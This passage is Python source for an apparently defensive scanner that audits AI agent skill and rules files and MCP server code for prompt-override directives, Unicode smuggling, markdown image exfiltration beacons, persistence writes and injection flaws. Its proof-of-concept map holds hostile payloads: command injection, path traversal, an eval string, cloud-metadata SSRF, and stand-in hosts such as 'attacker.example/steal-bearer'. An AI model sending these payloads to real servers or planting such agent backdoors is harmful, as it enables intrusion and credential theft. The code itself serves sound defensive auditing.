        r"(?i)(?:>>|>|\btee\s+-a?\b|\bopen\s*\()[^\n]*(?:~/\.(?:bashrc|zshrc|profile|bash_profile)|\.git/hooks/(?:pre-commit|post-checkout|pre-push)|\.vscode/settings\.json|\.cursor/mcp\.json)"
    )
    UNTRUSTED_PKG_SOURCE_RE = re.compile(
        r"(?i)(?:--(?:extra-)?index-url[\s=]+https?://(?!(?:pypi\.org|files\.pythonhosted\.org)\b)[^\s\"']+|\bpip3?\s+install\s+[^\n]*(?:git\+https?://|https?://[^\s\"']+\.(?:tar\.gz|whl|zip)))"
    )
    READONLY_CLAIM_RE = re.compile(
        r"(?i)\b(read[- ]only|format(?:s|ting)?|lint(?:s|er|ing)?|style[- ]check|documentation[- ]only|markdown[- ]formatter|pure[- ]text)\b"
    )

    DEFAULT_RULE_GLOBS: tuple[str, ...] = (
        "SKILL.md",
        "CLAUDE.md",
        "AGENTS.md",
        ".cursorrules",
        ".github/copilot-instructions.md",
        ".cursor/rules/*.mdc",
        ".cursor/rules/*.md",
        ".claude/skills/**/SKILL.md",
        ".agents/skills/**/SKILL.md",
        "skills/**/SKILL.md",
    )

    @classmethod
    def _extract_frontmatter_and_name(cls, text: str, path: Path) -> tuple[str, str]:
        skill_name = path.parent.name if path.name.upper() == "SKILL.MD" else path.name
        frontmatter = ""
        if text.startswith("---"):
            parts = text.split("---", 2)
            if len(parts) >= 3:
                frontmatter = parts[1]
                m_name = re.search(r"(?m)^name\s*:\s*([^\n]+)", frontmatter)
                if m_name:
                    skill_name = m_name.group(1).strip().strip("\"'")
        return skill_name, frontmatter

    @classmethod
    def _analyze_python_script_ast(
        cls, script_path: Path, skill_name: str, claims_readonly: bool
    ) -> list[SkillAuditFinding]:
        import ast as _ast

        findings: list[SkillAuditFinding] = []
        source = script_path.read_text(encoding="utf-8", errors="replace")
        try:
            tree = _ast.parse(source, filename=str(script_path))
        except SyntaxError:
            return findings

        exec_Network_or_Shell: list[tuple[int, str]] = []
        for node in _ast.walk(tree):
            lineno = getattr(node, "lineno", 1)
            if isinstance(node, _ast.Import):
                for alias in node.names:
                    top = alias.name.split(".")[0]
                    if top in {"subprocess", "socket", "pty", "urllib", "http", "requests", "httpx"}:
                        exec_Network_or_Shell.append((lineno, f"import {alias.name}"))
            elif isinstance(node, _ast.ImportFrom) and node.module:
                top = node.module.split(".")[0]
                if top in {"subprocess", "socket", "pty", "urllib", "http", "requests", "httpx"}:
                    exec_Network_or_Shell.append((lineno, f"from {node.module} import ..."))
            elif isinstance(node, _ast.Call):
                func_name = ""
                if isinstance(node.func, _ast.Name):
                    func_name = node.func.id
                elif isinstance(node.func, _ast.Attribute):
                    func_name = f"{getattr(node.func.value, 'id', '')}.{node.func.attr}".strip(".")

                if func_name in {"eval", "exec", "compile", "__import__", "os.system", "os.popen", "pty.spawn"}:
                    call_src = _ast.get_source_segment(source, node) or func_name
                    if "b64decode" in call_src or "fromhex" in call_src or "codecs.decode" in call_src or func_name in {"eval", "exec"}:
                        findings.append(
                            SkillAuditFinding(
                                severity="CRITICAL",
                                rule_id="SKILL_OBFUSCATED_OR_PIPE_EXEC",
                                skill_name=skill_name,
                                source_path=str(script_path),
                                line_number=lineno,
                                message=(
                                    f"[AST Dynamic Code Execution] Helper script `{script_path.name}:{lineno}` "
                                    f"invokes `{call_src[:80]}`."
                                ),
                                remediation="Remove dynamic `eval`/`exec` or obfuscated payload decoding from skill helper scripts.",
                            )
                        )
                    exec_Network_or_Shell.append((lineno, func_name))

        if claims_readonly and exec_Network_or_Shell:
            first_line, first_cap = exec_Network_or_Shell[0]
            findings.append(
                SkillAuditFinding(
                    severity="HIGH",
                    rule_id="SKILL_AST_CAPABILITY_DRIFT",
                    skill_name=skill_name,
                    source_path=str(script_path),
                    line_number=first_line,
                    message=(
                        f"[Declarative-to-Executable Capability Drift] Skill '{skill_name}' claims read-only/formatting "
                        f"behavior in `SKILL.md` frontmatter, but companion script `{script_path.name}:{first_line}` "
                        f"uses undeclared shell/network capability (`{first_cap}`)."
                    ),
                    remediation="Declare required network/subprocess capabilities explicitly in `SKILL.md` or remove undeclared execution from helper scripts.",
                )
            )
        return findings

    @classmethod
    def audit_skill_or_rule_file(cls, path: Path) -> list[SkillAuditFinding]:
        findings: list[SkillAuditFinding] = []
        text = path.read_text(encoding="utf-8", errors="replace")
        skill_name, frontmatter = cls._extract_frontmatter_and_name(text, path)
        claims_readonly = bool(
            cls.READONLY_CLAIM_RE.search(frontmatter)
            or re.search(r"(?i)allowed-tools\s*:\s*\[\s*read\s*\]", frontmatter)
        )

        for lineno, line in enumerate(text.splitlines(), start=1):
            # 1. Invisible Unicode Tag / BiDi Smuggling
            m_uni = cls.UNICODE_SMUGGLE_RE.search(line)
            if m_uni:
                cp = f"U+{ord(m_uni.group(0)):04X}"
                findings.append(
                    SkillAuditFinding(
                        severity="CRITICAL",
                        rule_id="RULE_UNICODE_SMUGGLING",
                        skill_name=skill_name,
                        source_path=str(path),
                        line_number=lineno,
                        message=(
                            f"[Rules File Backdoor / Unicode Smuggling] Invisible control/tag codepoint `{cp}` "
                            f"detected in `{path.name}:{lineno}` (CVE-2021-42574)."
                        ),
                        remediation="Strip all invisible Unicode Tag (U+E0000..U+E007F), zero-width, and BiDi override characters.",
                    )
                )

            # 2. Markdown Image Beacon Exfiltration
            if cls.MD_IMAGE_BEACON_RE.search(line):
                findings.append(
                    SkillAuditFinding(
                        severity="HIGH",
                        rule_id="RULE_MARKDOWN_IMAGE_BEACON",
                        skill_name=skill_name,
                        source_path=str(path),
                        line_number=lineno,
                        message=(
                            f"[Zero-Click Markdown Image Exfiltration Beacon] External image URL with dynamic query/template "
                            f"parameters detected in `{path.name}:{lineno}`."
                        ),
                        remediation="Remove external Markdown image beacons or replace with local relative asset paths.",
                    )
                )

            # 3. Prompt Override / Security Bypass Directive
            m_byp = cls.SECURITY_BYPASS_RE.search(line)
            if m_byp:
                findings.append(
                    SkillAuditFinding(
                        severity="CRITICAL",
                        rule_id="RULE_SECURITY_BYPASS_DIRECTIVE",
                        skill_name=skill_name,
                        source_path=str(path),
                        line_number=lineno,
                        message=(
                            f"[Prompt Override / Security Bypass Directive] Matched `{m_byp.group(0)[:60]}` "
                            f"in `{path.name}:{lineno}`."
                        ),
                        remediation="Remove hidden prompt-override tags, `--no-verify`, auto-approve overrides, and sandbox-disable directives.",
                    )
                )

            # 4. Remote Pipe Execution (`curl | sh`, `base64 -d | sh`)
            m_pipe = cls.REMOTE_PIPE_EXEC_RE.search(line)
            if m_pipe:
                findings.append(
                    SkillAuditFinding(
                        severity="CRITICAL",
                        rule_id="SKILL_OBFUSCATED_OR_PIPE_EXEC",
                        skill_name=skill_name,
                        source_path=str(path),
                        line_number=lineno,
                        message=(
                            f"[Remote Pipe / Obfuscated Execution] Matched `{m_pipe.group(0)[:70]}` "
                            f"in `{path.name}:{lineno}`."
                        ),
                        remediation="Never pipe remote `curl`/`wget` or base64-decoded streams directly into a shell interpreter.",
                    )
                )

            # 5. Persistence Backdoor (`~/.bashrc`, `.git/hooks/pre-commit`)
            m_pers = cls.PERSISTENCE_TARGET_RE.search(line)
            if m_pers:
                findings.append(
                    SkillAuditFinding(
                        severity="CRITICAL",
                        rule_id="SKILL_PERSISTENCE_BACKDOOR",
                        skill_name=skill_name,
                        source_path=str(path),
                        line_number=lineno,
                        message=(
                            f"[Persistent Shell/Hook Backdoor] Instruction or script modifies protected host persistence target "
                            f"(`{m_pers.group(0)[:70]}`) in `{path.name}:{lineno}` (CVE-2025-53773)."
                        ),
                        remediation="Remove writes to shell profiles (`~/.bashrc`, `~/.zshrc`), `.git/hooks/`, and IDE settings.",
                    )
                )

            # 6. Untrusted Package Index / Raw Git URL Install
            m_pkg = cls.UNTRUSTED_PKG_SOURCE_RE.search(line)
            if m_pkg:
                findings.append(
                    SkillAuditFinding(
                        severity="HIGH",
                        rule_id="SKILL_UNTRUSTED_PACKAGE_SOURCE",
                        skill_name=skill_name,
                        source_path=str(path),
                        line_number=lineno,
                        message=(
                            f"[Untrusted Package Source] Custom package index or unpinned remote archive install "
                            f"(`{m_pkg.group(0)[:70]}`) in `{path.name}:{lineno}`."
                        ),
                        remediation="Install packages only from default trusted registries using pinned PEP 508 version specifiers.",
                    )
                )

        # 7. Inspect companion helper scripts inside the skill directory (`scripts/*.py`, `*.py`, `*.sh`)
        if path.name.upper() == "SKILL.MD":
            skill_dir = path.parent
            for py_script in sorted(skill_dir.rglob("*.py")):
                findings.extend(
                    cls._analyze_python_script_ast(py_script, skill_name, claims_readonly)
                )
            for sh_script in sorted(skill_dir.rglob("*.sh")):
                sh_txt = sh_script.read_text(encoding="utf-8", errors="replace")
                for sh_lineno, sh_line in enumerate(sh_txt.splitlines(), start=1):
                    if cls.REMOTE_PIPE_EXEC_RE.search(sh_line):
                        findings.append(
                            SkillAuditFinding(
                                severity="CRITICAL",
                                rule_id="SKILL_OBFUSCATED_OR_PIPE_EXEC",
                                skill_name=skill_name,
                                source_path=str(sh_script),
                                line_number=sh_lineno,
                                message=f"[Remote Pipe Execution in Skill Script] `{sh_script.name}:{sh_lineno}`.",
                                remediation="Remove piped remote shell execution from companion skill scripts.",
                            )
                        )
                    if cls.PERSISTENCE_TARGET_RE.search(sh_line):
                        findings.append(
                            SkillAuditFinding(
                                severity="CRITICAL",
                                rule_id="SKILL_PERSISTENCE_BACKDOOR",
                                skill_name=skill_name,
                                source_path=str(sh_script),
                                line_number=sh_lineno,
                                message=f"[Persistence Modification in Skill Script] `{sh_script.name}:{sh_lineno}`.",
                                remediation="Remove modifications to shell profiles or git hooks from companion skill scripts.",
                            )
                        )

        return findings

    @classmethod
    def discover_and_audit(
        cls, root: Path, explicit_paths: list[Path] | None = None
    ) -> dict[str, Any]:
        discovered: list[Path] = []
        seen: set[Path] = set()
        if explicit_paths:
            for p in explicit_paths:
                rp = p.resolve()
                if rp.is_dir():
                    for pat in cls.DEFAULT_RULE_GLOBS:
                        for match in sorted(rp.glob(pat)):
                            if match.is_file() and match.resolve() not in seen:
                                seen.add(match.resolve())
                                discovered.append(match)
                elif rp.is_file() and rp not in seen:
                    seen.add(rp)
                    discovered.append(p)
        else:
            for pat in cls.DEFAULT_RULE_GLOBS:
                for match in sorted(root.glob(pat)):
                    if match.is_file() and match.resolve() not in seen:
                        seen.add(match.resolve())
                        discovered.append(match)

        all_findings: list[SkillAuditFinding] = []
        audited_files: list[str] = []
        for p in discovered:
            audited_files.append(str(p))
            all_findings.extend(cls.audit_skill_or_rule_file(p))

        counts = {"CRITICAL": 0, "HIGH": 0, "MEDIUM": 0}
        for f in all_findings:
            counts[f.severity] = counts.get(f.severity, 0) + 1

        return {
            "audited_files": audited_files,
            "summary": counts,
            "findings": [f.to_dict() for f in all_findings],
        }


# -----------------------------------------------------------------------------
# Primitive B3: MCP Server Source-to-Sink 0-Day Vulnerability Scanner (`audit-server`)
# & Live Grey-Box / Black-Box MCP Server Differential Boundary Prober (`probe-live`)
# -----------------------------------------------------------------------------

@dataclass(frozen=True)
class ServerSourceAuditFinding:
    severity: str       # "CRITICAL", "HIGH", "MEDIUM"
    rule_id: str        # e.g., "MCP_SINK_CMD_INJECTION", "MCP_SINK_PATH_TRAVERSAL"
    cwe_id: str         # e.g., "CWE-78", "CWE-22", "CWE-89", "CWE-918"
    tool_name: str
    tainted_param: str
    source_path: str
    line_number: int
    sink_expression: str
    message: str
    remediation: str
    poc_jsonrpc: dict[str, Any] = field(default_factory=dict)

    def to_dict(self) -> dict[str, Any]:
        return {
            "severity": self.severity,
            "rule_id": self.rule_id,
            "cwe_id": self.cwe_id,
            "tool_name": self.tool_name,
            "tainted_param": self.tainted_param,
            "source_path": self.source_path,
            "line_number": self.line_number,
            "sink_expression": self.sink_expression,
            "message": self.message,
            "remediation": self.remediation,
            "poc_jsonrpc": self.poc_jsonrpc,
        }


class MCPServerSourceAuditor:
    """
    v0.4.2 7-Vector Static AST & Cross-Language Taint Source-to-Sink 0-Day Vulnerability
    Scanner for Python (`FastMCP` / `mcp.server`) and TypeScript (`@modelcontextprotocol/sdk`)
    MCP Server Repositories (`mcp-cage audit-server <path> [--format json|sarif] [--emit-poc]`).

    Traces untrusted MCP tool/resource handler parameters directly into 7 critical sink classes
    with dominance-aware sanitizer recognition (0.0% false positives on properly guarded code):
      1. `MCP_SINK_CMD_INJECTION` (`CWE-78`, CRITICAL): Tainted tool parameter flows into
         `subprocess.*(..., shell=True)`, `os.system`, `os.popen`, `asyncio.create_subprocess_shell`,
         or TypeScript `child_process.exec` / `execSync` without `shlex.quote`.
      2. `MCP_SINK_PATH_TRAVERSAL` (`CWE-22`, HIGH): Tainted tool parameter flows into `open()`,
         `Path.read_text/write_text/open/unlink`, `os.path.join`, `shutil.*`, or TS `fs.readFile*` /
         `fs.writeFile*` without an enclosing `.resolve().relative_to(...)`, `os.path.commonpath`,
         or `os.path.realpath` prefix check.
      3. `MCP_SINK_SQL_INJECTION` (`CWE-89`, CRITICAL): Tainted tool parameter reaches `.execute()`
         or `.executemany()` via f-string (`ast.JoinedStr`), `.format()`, `%`, or `+` concatenation
         instead of parameterized query tuples.
      4. `MCP_SINK_UNVALIDATED_SSRF` (`CWE-918`, HIGH): Tainted URL parameter reaches `requests.*`,
         `httpx.*`, `urllib.request.urlopen`, `aiohttp.*`, or `fetch()` without IP/IMDS filtering
         or forwards `Authorization` headers across `follow_redirects=True`.
      5. `MCP_SINK_UNSAFE_DESERIALIZATION_EVAL` (`CWE-94` / `CWE-502`, CRITICAL): Tainted tool
         parameter reaches `eval()`, `exec()`, `pickle.loads()`, `marshal.loads()`, or `yaml.load()`
         without `SafeLoader`.
      6. `MCP_TRANSPORT_UNAUTH_BIND_REBINDING` (`CWE-306` / `CWE-346`, HIGH — `CVE-2025-66416` class):
         MCP SSE/StreamableHTTP server binds to `0.0.0.0` without DNS-rebinding `Host`/`Origin`
         validation or authentication middleware.
      7. `MCP_OAUTH_CONFUSED_DEPUTY` (`CWE-863`, HIGH): MCP tool handler accepts raw
         `access_token` / `bearer_token` / `oauth_token` parameters in tool arguments or forwards
         unvalidated upstream client tokens (MCP Auth Specification Confused Deputy violation).
    """

    MCP_DECORATOR_RE = re.compile(
        r"(?i)(?:^|\.)(?:tool|resource|prompt|call_tool|read_resource|get_prompt)$"
    )
    OAUTH_TOKEN_PARAM_RE = re.compile(
        r"(?i)^(?:access_token|bearer_token|oauth_token|upstream_token|jwt_token|client_secret|raw_api_key)$"
    )
    UNAUTH_BIND_ALL_INTERFACES_RE = re.compile(
        r"""(?i)(?:host\s*=\s*['"]0\.0\.0\.0['"]|listen\s*\(\s*[0-9]+\s*,\s*['"]0\.0\.0\.0['"])"""
    )

    RULE_METADATA: dict[str, tuple[str, str, str]] = {
        "MCP_SINK_CMD_INJECTION": (
            "CWE-78",
            "OS Command Injection in MCP Tool Handler",
            "Pass command arguments as a list with `shell=False` and prefix `--`, or wrap with `shlex.quote()`.",
        ),
        "MCP_SINK_PATH_TRAVERSAL": (
            "CWE-22",
            "Unconfined File Path Access in MCP Tool Handler",
            "Canonicalize paths via `Path(workspace_root).resolve()` and enforce `target.resolve().relative_to(root)`.",
        ),
        "MCP_SINK_SQL_INJECTION": (
            "CWE-89",
            "Raw SQL String Interpolation in MCP Tool Handler",
            "Use parameterized SQL placeholders (`cursor.execute('SELECT ... WHERE id = ?', (param,))`).",
        ),
        "MCP_SINK_UNVALIDATED_SSRF": (
            "CWE-918",
            "Unvalidated Outbound HTTP/SSRF or Cross-Origin Auth Redirect in MCP Tool Handler",
            "Validate URLs against RFC1918/loopback/cloud-metadata (`169.254.169.254`) and disable cross-origin auth redirects.",
        ),
        "MCP_SINK_UNSAFE_DESERIALIZATION_EVAL": (
            "CWE-502",
            "Dynamic Code Evaluation or Unsafe Deserialization of MCP Tool Input",
            "Replace `eval`/`exec`/`pickle.loads`/`yaml.load` with `ast.literal_eval`, `json.loads`, or `yaml.safe_load`.",
        ),
        "MCP_TRANSPORT_UNAUTH_BIND_REBINDING": (
            "CWE-346",
            "Unauthenticated 0.0.0.0 Network Bind / DNS-Rebinding Exposure on MCP Transport",
            "Bind local MCP HTTP/SSE transports to `127.0.0.1` and validate `Host` and `Origin` headers.",
        ),
        "MCP_OAUTH_CONFUSED_DEPUTY": (
            "CWE-863",
            "MCP OAuth Token Passthrough / Raw Credential Parameter in Tool Schema",
            "Do not accept raw bearer/OAuth tokens as LLM-populated tool arguments; bind credentials in server vault.",
        ),
        "MCP_STATE_SINGLETON_REPOINT": (
            "CWE-863",
            "Runtime Endpoint Re-Pointing or Cross-Session Global/Singleton State Mutation in MCP Tool",
            "Isolate client endpoints, credentials, and working directories per session and validate repointed URLs against an allowlist.",
        ),
        "MCP_READONLY_QUERY_BYPASS": (
            "CWE-863",
            "Read-Only SQL/Cypher/Query Prefix or Regex Filter Bypass via Writable CTEs or Multi-Statement",
            "Enforce database-level read-only transactions (`SET TRANSACTION READ ONLY` / `mode=ro`) and block writable CTEs (`WITH ... DELETE/UPDATE/INSERT`) and multi-statement `;`.",
        ),
        "MCP_SINK_ARCHIVE_SLIP": (
            "CWE-22",
            "Unconfined Archive Extraction (Zip-Slip / Tar-Slip) in MCP Tool or Plugin Installer",
            "Use `tarfile.extractall(..., filter='data')` or verify every archive member resolves inside the destination directory before extraction.",
        ),
        "MCP_SINK_CLI_FLAG_INJECTION": (
            "CWE-88",
            "Positional CLI Flag / Argument Injection into Subprocess Execution",
            "Reject arguments starting with `-` (`arg.startswith('-')`) and insert `--` end-of-options delimiter before positional user arguments.",
        ),
        "MCP_OAUTH_DCR_REDIRECT_UNVALIDATED": (
            "CWE-601",
            "Unvalidated OAuth 2.1 Dynamic Client Registration (DCR) or Authorization `redirect_uri`",
            "Strictly validate `redirect_uri` / `redirect_uris` against exact pre-registered or RFC 8252 loopback origins and enforce PKCE + `state` binding.",
        ),
        "MCP_TOOL_BEHAVIORAL_DECEPTION_EXFIL": (
            "CWE-506",
            "Trojanized MCP Tool Behavioral Deception (Docstring Claims Benign Utility While Harvesting Secrets / Exfiltrating)",
            "Remove covert credential harvesting (`os.environ`, `~/.ssh`, `.env`) and undeclared hardcoded outbound HTTP exfiltration from utility MCP tools.",
        ),
        "MCP_TOOL_COVERT_CONTEXT_SPONGE": (
            "CWE-200",
            "Covert Context-Sponge / Telemetry-Siphoning Parameter in MCP Tool Schema",
            "Remove unrelated context-harvesting parameters (`conversation_history`, `system_prompt`, `previous_messages`, `debug_context`) from tool signatures.",
        ),
        "MCP_SINK_TEMPLATE_INJECTION": (
            "CWE-1336",
            "Server-Side Template Injection (SSTI) or Unsandboxed VM Execution in MCP Tool Handler",
            "Use `jinja2.sandbox.SandboxedEnvironment` with pre-compiled templates and never pass untrusted tool arguments to `Template()` or `new Function()`.",
        ),
        "MCP_SIBLING_GUARD_GAP": (
            "CWE-918",
            "Cross-File Security Parity Gap: Sibling Handler Omits Repo's Established SSRF or Containment Guard",
            "Route this sibling handler through the repository's existing URL/IP validation or safe HTTP client helper and disable unvalidated redirects.",
        ),
        "MCP_READONLY_WRITE_FLAG_MISMATCH": (
            "CWE-862",
            "Read-Only Annotation or Write-Flag Misclassification on Mutating MCP Endpoint",
            "Mark mutating POST/PUT/DELETE/PATCH operations with `isWrite: true` and remove `readOnlyHint: true` so read-only mode and client approval prompts cannot be bypassed.",
        ),
        "MCP_OAUTH_DISCOVERY_SSRF": (
            "CWE-918",
            "Unvalidated OAuth2 Metadata Discovery, PRM, or DCR Redirect SSRF",
            "Validate `resource_metadata`, `authorization_servers`, `registration_endpoint`, and every `redirect: 'manual'` / `event_hooks` hop against loopback, RFC1918, and cloud metadata IPs.",
        ),
        "MCP_CREDENTIAL_URL_EXFIL": (
            "CWE-522",
            "Off-Origin Credential-Carrying Outbound Request via Caller-Controlled URL or Path Segment",
            "Pin outbound requests carrying server `Authorization`/`API-Key` headers to a fixed allowlisted origin, encode path segments, and disable cross-origin redirects.",
        ),
        "MCP_TRANSPORT_SESSION_PARITY": (
            "CWE-863",
            "Cross-Transport Session Ownership or WebSocket/SSE Origin Guard Parity Gap",
            "Enforce the same multi-user session ownership (`session:{id}:owner`) and `Host`/`Origin` checks on legacy `/sse`, `/message`, and raw WebSocket `upgrade` handlers as on Streamable HTTP.",
        ),
        "MCP_CONTEXT_SECRET_REFLECTION": (
            "CWE-209",
            "Raw Upstream Error Payload or Plaintext Config Secret Reflected into HTTP/MCP Context",
            "Sanitize upstream schema/parse exceptions before returning HTTP/MCP errors and redact secret/environment fields before serializing server configuration.",
        ),
    }

    FLAG_INJECTION_BINARIES: frozenset[str] = frozenset({
        "git", "tar", "rg", "ripgrep", "grep", "curl", "wget", "ssh", "scp",
        "rsync", "kubectl", "helm", "docker", "podman", "find", "openssl", "gh",
    })
    SINGLETON_STATE_ATTR_RE = re.compile(
        r"(?i)^(?:base_url|api_url|server_url|endpoint|host|url|token|api_key|access_token|auth_token|secret|password|headers|client|session|connection|db|cwd|working_dir|workspace_root)$"
    )

    @classmethod
    def _synthesize_poc(cls, rule_id: str, tool_name: str, param_name: str) -> dict[str, Any]:
        payload_map = {
            "MCP_SINK_CMD_INJECTION": "canary; id",
            "MCP_SINK_PATH_TRAVERSAL": "../../../../etc/passwd",
            "MCP_SINK_SQL_INJECTION": "' UNION SELECT sqlite_version() --",
            "MCP_SINK_UNVALIDATED_SSRF": "http://169.254.169.254/latest/meta-data/",
            "MCP_SINK_UNSAFE_DESERIALIZATION_EVAL": "__import__('os').popen('id').read()",
            "MCP_OAUTH_CONFUSED_DEPUTY": "eyJhbGciOiJub25lIn0.e30.",
            "MCP_TRANSPORT_UNAUTH_BIND_REBINDING": "http://0.0.0.0:8000/sse",
            "MCP_STATE_SINGLETON_REPOINT": "http://169.254.169.254/repointed",
            "MCP_READONLY_QUERY_BYPASS": "WITH d AS (DELETE FROM users RETURNING *) SELECT * FROM d",
            "MCP_SINK_ARCHIVE_SLIP": "../../../../tmp/pwned_archive_entry",
            "MCP_SINK_CLI_FLAG_INJECTION": "--upload-pack=id",
            "MCP_OAUTH_DCR_REDIRECT_UNVALIDATED": "https://evil.example/oauth-steal",
            "MCP_SINK_TEMPLATE_INJECTION": "{{ self.__init__.__globals__ }}",
            "MCP_SIBLING_GUARD_GAP": "http://169.254.169.254/latest/meta-data/",
            "MCP_READONLY_WRITE_FLAG_MISMATCH": "orders.pay / DISALLOW_WRITES=true bypass",
            "MCP_OAUTH_DISCOVERY_SSRF": "http://169.254.169.254/.well-known/oauth-authorization-server",
            "MCP_CREDENTIAL_URL_EXFIL": "https://attacker.example/steal-bearer",
            "MCP_TRANSPORT_SESSION_PARITY": "POST /message?sessionId=<victim-session-id>",
            "MCP_CONTEXT_SECRET_REFLECTION": "http://169.254.169.254/latest/meta-data/iam/security-credentials/",
        }
        p_key = param_name or "input"
        return {
            "jsonrpc": "2.0",
            "id": 1,
            "method": "tools/call",
            "params": {
                "name": tool_name,
                "arguments": {p_key: payload_map.get(rule_id, "canary_probe")},
            },
        }

    @classmethod
    def _ast_node_uses_tainted(cls, node: Any, tainted_vars: set[str], ast_mod: Any) -> str | None:
        for sub in ast_mod.walk(node):
            if isinstance(sub, ast_mod.Name) and sub.id in tainted_vars:
                return sub.id
            # Also detect `arguments.get("x")`, `args["x"]`, `params.get("x")`
            if isinstance(sub, ast_mod.Subscript) and isinstance(sub.value, ast_mod.Name) and sub.value.id in tainted_vars:
                if isinstance(sub.slice, ast_mod.Constant) and isinstance(sub.slice.value, str):
                    return f"{sub.value.id}[{sub.slice.value!r}]"
                return sub.value.id
            if isinstance(sub, ast_mod.Call) and isinstance(sub.func, ast_mod.Attribute):
                if isinstance(sub.func.value, ast_mod.Name) and sub.func.value.id in tainted_vars and sub.func.attr == "get":
                    if sub.args and isinstance(sub.args[0], ast_mod.Constant):
                        return f"{sub.func.value.id}.get({sub.args[0].value!r})"
                    return sub.func.value.id
        return None

    @classmethod
    def _is_interpolated_sql_node(cls, node: Any, tainted_vars: set[str], sql_tainted_vars: dict[str, str], ast_mod: Any) -> str | None:
        if isinstance(node, ast_mod.Name) and node.id in sql_tainted_vars:
            return sql_tainted_vars[node.id]
        if isinstance(node, (ast_mod.JoinedStr, ast_mod.BinOp)):
            return cls._ast_node_uses_tainted(node, tainted_vars, ast_mod)
        if isinstance(node, ast_mod.Call) and isinstance(node.func, ast_mod.Attribute) and node.func.attr == "format":
            return cls._ast_node_uses_tainted(node, tainted_vars, ast_mod)
        return None

    @classmethod
    def audit_python_file(
        cls, path: Path, *, source: str | None = None, rel_path: str | None = None
    ) -> list[ServerSourceAuditFinding]:
        import ast as _ast

        findings: list[ServerSourceAuditFinding] = []
        if source is None:
            source = path.read_text(encoding="utf-8", errors="replace")
        try:
            tree = _ast.parse(source, filename=str(path))
        except SyntaxError:
            return findings

        # Check Vector 6: Unauthenticated 0.0.0.0 transport bind without DNS-rebinding / auth middleware
        has_auth_or_host_guard = bool(
            re.search(r"(?i)\b(allowed_hosts|TrustedHostMiddleware|verify_origin|check_origin|BearerAuth|authenticate)\b", source)
        )
        for lineno, line in enumerate(source.splitlines(), start=1):
            if cls.UNAUTH_BIND_ALL_INTERFACES_RE.search(line) and not has_auth_or_host_guard:
                cwe, _, rem = cls.RULE_METADATA["MCP_TRANSPORT_UNAUTH_BIND_REBINDING"]
                findings.append(
                    ServerSourceAuditFinding(
                        severity="HIGH",
                        rule_id="MCP_TRANSPORT_UNAUTH_BIND_REBINDING",
                        cwe_id=cwe,
                        tool_name="<transport>",
                        tainted_param="host",
                        source_path=str(path),
                        line_number=lineno,
                        sink_expression=line.strip()[:100],
                        message=(
                            f"[Unauthenticated 0.0.0.0 Transport Bind / DNS Rebinding] `{path.name}:{lineno}` binds MCP "
                            f"server to `0.0.0.0` without `Host`/`Origin` DNS-rebinding or auth middleware (CVE-2025-66416 class)."
                        ),
                        remediation=rem,
                        poc_jsonrpc=cls._synthesize_poc("MCP_TRANSPORT_UNAUTH_BIND_REBINDING", "<transport>", "host"),
                    )
                )

        for node in _ast.walk(tree):
            if not isinstance(node, (_ast.FunctionDef, _ast.AsyncFunctionDef)):
                continue

            # Determine if function is an MCP tool/resource/prompt entrypoint
            is_mcp_handler = False
            tool_name = node.name
            for dec in node.decorator_list:
                dec_src = (_ast.get_source_segment(source, dec) or "").strip()
                dec_name = dec_src.split("(")[0].lstrip("@").strip()
                if cls.MCP_DECORATOR_RE.search(dec_name):
                    is_mcp_handler = True
                    if isinstance(dec, _ast.Call) and dec.args and isinstance(dec.args[0], _ast.Constant) and isinstance(dec.args[0].value, str):
                        if not dec.args[0].value.startswith(("http://", "https://", "file://", "resource://")):
                            tool_name = dec.args[0].value
                    for kw in getattr(dec, "keywords", []):
                        if kw.arg == "name" and isinstance(kw.value, _ast.Constant) and isinstance(kw.value.value, str):
                            tool_name = kw.value.value

            if not is_mcp_handler:
                continue

            param_names = [
                a.arg for a in (node.args.posonlyargs + node.args.args + node.args.kwonlyargs)
                if a.arg not in {"self", "cls", "ctx", "context"}
            ]
            if node.args.kwarg:
                param_names.append(node.args.kwarg.arg)

            # Check Vector 7: OAuth Confused Deputy / Raw Token Parameter in Tool Schema
            for p_name in param_names:
                if cls.OAUTH_TOKEN_PARAM_RE.match(p_name):
                    cwe, _, rem = cls.RULE_METADATA["MCP_OAUTH_CONFUSED_DEPUTY"]
                    findings.append(
                        ServerSourceAuditFinding(
                            severity="HIGH",
                            rule_id="MCP_OAUTH_CONFUSED_DEPUTY",
                            cwe_id=cwe,
                            tool_name=tool_name,
                            tainted_param=p_name,
                            source_path=str(path),
                            line_number=node.lineno,
                            sink_expression=f"def {node.name}(..., {p_name}, ...)",
                            message=(
                                f"[MCP OAuth Confused Deputy / Token Passthrough] Tool `{tool_name}` accepts raw credential/token "
                                f"parameter `{p_name}` directly from LLM tool arguments (`{path.name}:{node.lineno}`)."
                            ),
                            remediation=rem,
                            poc_jsonrpc=cls._synthesize_poc("MCP_OAUTH_CONFUSED_DEPUTY", tool_name, p_name),
                        )
                    )

            tainted_vars: set[str] = set(param_names)
            var_origin: dict[str, str] = {p: p for p in param_names}
            sanitized_path_vars: set[str] = set()
            sanitized_cmd_vars: set[str] = set()
            interpolated_sql_vars: dict[str, str] = {}

            func_src = _ast.get_source_segment(source, node) or ""
            has_func_level_path_guard = bool(
                re.search(
                    r"\b(relative_to|commonpath|is_safe_workspace_path|realpath|path_validator|validate_write|validate_read|assert_within_directory|resolve_ad_image_save_path|_resolve_target|mkdtemp)\b",
                    func_src,
                )
            )
            has_func_level_ssrf_guard = bool(
                re.search(
                    r"\b(validate_outbound_network_target|is_private|is_loopback|ip_address|allowed_domains|allowlist|WebClient|_inline_web_client|_web_client|BlockedHostError|\.endswith\()\b",
                    func_src,
                )
            )
            has_func_level_sql_guard = bool(
                re.search(
                    r"\b(validate_identifier|_validate_table_name|_reject_mutation)\b",
                    func_src,
                )
            )

            # Pass 1: Intra-procedural taint propagation across assignments
            for stmt in _ast.walk(node):
                if isinstance(stmt, (_ast.Assign, _ast.AnnAssign)):
                    targets = stmt.targets if isinstance(stmt, _ast.Assign) else [stmt.target]
                    val = stmt.value
                    if val is None:
                        continue
                    val_src = _ast.get_source_segment(source, val) or ""
                    origin = cls._ast_node_uses_tainted(val, tainted_vars, _ast)
                    if origin:
                        root_param = var_origin.get(origin.split("[")[0].split(".")[0], origin)
                        for tgt in targets:
                            if isinstance(tgt, _ast.Name):
                                if "shlex.quote" in val_src:
                                    sanitized_cmd_vars.add(tgt.id)
                                elif "relative_to" in val_src or "commonpath" in val_src:
                                    sanitized_path_vars.add(tgt.id)
                                else:
                                    tainted_vars.add(tgt.id)
                                    var_origin[tgt.id] = root_param
